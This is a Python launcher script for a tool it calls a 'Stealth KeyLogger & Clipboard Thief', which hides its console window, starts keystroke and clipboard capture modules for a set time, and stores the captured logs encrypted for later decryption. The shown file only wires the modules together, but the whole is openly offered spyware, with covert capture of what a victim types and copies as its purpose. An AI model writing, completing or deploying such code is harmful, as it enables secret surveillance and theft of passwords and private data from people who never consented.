import argparse
import time
import signal
import sys
from src.stealth import Stealth
from src.keylogger import KeyLogger
from src.clipboard_monitor import ClipboardMonitor

def signal_handler(sig, frame):
    print("\n[!] Shutting down...")
    sys.exit(0)

def main():
    parser = argparse.ArgumentParser(description="Stealth KeyLogger & Clipboard Thief")
    parser.add_argument("--stealth", action="store_true", help="Hide console and run silently")
    parser.add_argument("--duration", type=int, default=60, help="Run duration in seconds (default: 60)")
    args = parser.parse_args()

    # Register Ctrl+C handler
    signal.signal(signal.SIGINT, signal_handler)

    # Initialize stealth
    if args.stealth:
        Stealth().enable()
        print("[*] Stealth mode enabled.")

    # Start modules
    keylogger = KeyLogger()
    clip_monitor = ClipboardMonitor()

    keylogger.start()
    clip_monitor.start()

    print(f"[*] Running for {args.duration} seconds...")
    time.sleep(args.duration)

    # Stop gracefully
    keylogger.stop()
    clip_monitor.stop()
    print("[*] Logs saved encrypted. Decrypt them using src/crypto.py")

if __name__ == "__main__":
    main()